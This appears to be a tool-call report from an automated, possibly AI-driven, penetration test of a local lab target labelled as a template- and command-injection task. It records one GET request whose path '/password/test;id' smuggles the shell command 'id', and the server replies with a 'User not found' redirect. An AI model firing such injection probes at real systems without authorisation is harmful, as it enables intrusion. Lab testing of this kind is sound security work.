# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-9
- **Identifier**: ssti_cmd_injection_password_en
- **Call ID**: 3KZo389YjCrF8tfZSiPNsZknasD

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32810/password/test;id
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32810/password/test;id)
[info] request packet (186 bytes):
GET /password/test;id HTTP/1.1
Host: 127.0.0.1:32810
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32810 is open
[info] dns: 151ns, connect: 255.616µs, server: 6.693705ms, total: 7.294238ms
[info] response: HTTP/1.1 302 FOUND (body size: 231)
[info] response packet [size:481] saved to /home/djx/yakit-projects/temp/http-response-2971561826.txt
[info] response packet (481 bytes):
HTTP/1.1 302 FOUND
Date: Wed, 09 Dec 2026 03:04:08 GMT
Server: Apache/2.4.67 (Debian)
Location: /?error=User+not+found
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 231

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/?error=User+not+found">/?error=User+not+found</a>. If not, click the link.

``````````

## STDERR

(empty)
